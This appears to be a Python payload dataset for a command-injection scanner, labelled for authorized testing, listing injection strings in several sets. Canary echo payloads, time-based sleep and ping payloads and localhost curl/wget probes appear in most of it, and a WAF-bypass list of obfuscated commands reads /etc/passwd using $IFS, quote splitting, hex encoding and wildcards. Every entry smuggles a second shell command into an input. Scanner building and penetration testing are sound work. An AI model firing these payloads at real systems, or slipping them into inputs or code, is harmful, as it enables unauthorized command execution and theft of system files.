"""
OS Command Injection Payload Dataset
For authorized security testing only.
"""


def canary_payloads(canary):
    """Generate command injection payloads that echo a canary string."""
    return [
        f"; echo {canary}",
        f"| echo {canary}",
        f"`echo {canary}`",
        f"$( echo {canary})",
        f"&& echo {canary}",
        f"|| echo {canary}",
        f"\necho {canary}",
        f"; echo {canary} ;",
        f"| echo {canary} |",
        f";echo {canary}",
        f"|echo {canary}",
        f"`echo {canary}`",
        f"$(echo {canary})",
        # Space bypass with $IFS
        f";echo${{IFS}}{canary}",
        f"|echo${{IFS}}{canary}",
        # Windows
        f"& echo {canary}",
        f"| echo {canary}",
        f"&& echo {canary} &&",
    ]


# Time-based detection: (payload, threshold_seconds)
TIME_PAYLOADS = [
    ("; sleep 3", 2.5),
    ("| sleep 3", 2.5),
    ("$(sleep 3)", 2.5),
    ("`sleep 3`", 2.5),
    ("; sleep${IFS}3", 2.5),
    ("%0asleep 3", 2.5),
    ("%0asleep${IFS}3", 2.5),
    ("&& sleep 3", 2.5),
    ("|| sleep 3", 2.5),
    ("\nsleep 3\n", 2.5),
    # Encoded
    (";%20sleep%203", 2.5),
    # Windows
    ("& ping -n 4 127.0.0.1", 2.5),
    ("| timeout 3", 2.5),
    ("& timeout /T 3", 2.5),
]

# Blind payloads using DNS/network
BLIND_PAYLOADS = [
    "; ping -c 3 127.0.0.1",
    "| ping -c 3 127.0.0.1",
    "$(ping -c 3 127.0.0.1)",
    "`ping -c 3 127.0.0.1`",
    "; curl http://127.0.0.1:9999",
    "| wget http://127.0.0.1:9999",
]

# WAF bypass techniques
WAF_BYPASS = [
    # $IFS instead of space
    ";cat${IFS}/etc/passwd",
    ";cat$IFS/etc/passwd",
    # Hex encoding
    ";$(printf '\\x63\\x61\\x74 /etc/passwd')",
    # Single-char variables
    ";c'a't /etc/passwd",
    ";c\"a\"t /etc/passwd",
    # Backtick nesting
    ";`echo cat` /etc/passwd",
    # Wildcard
    ";cat /etc/pass??",
    ";cat /etc/pass*",
    # Concatenation
    ";/b'i'n/cat /etc/passwd",
    ";/b\"i\"n/cat /etc/passwd",
]
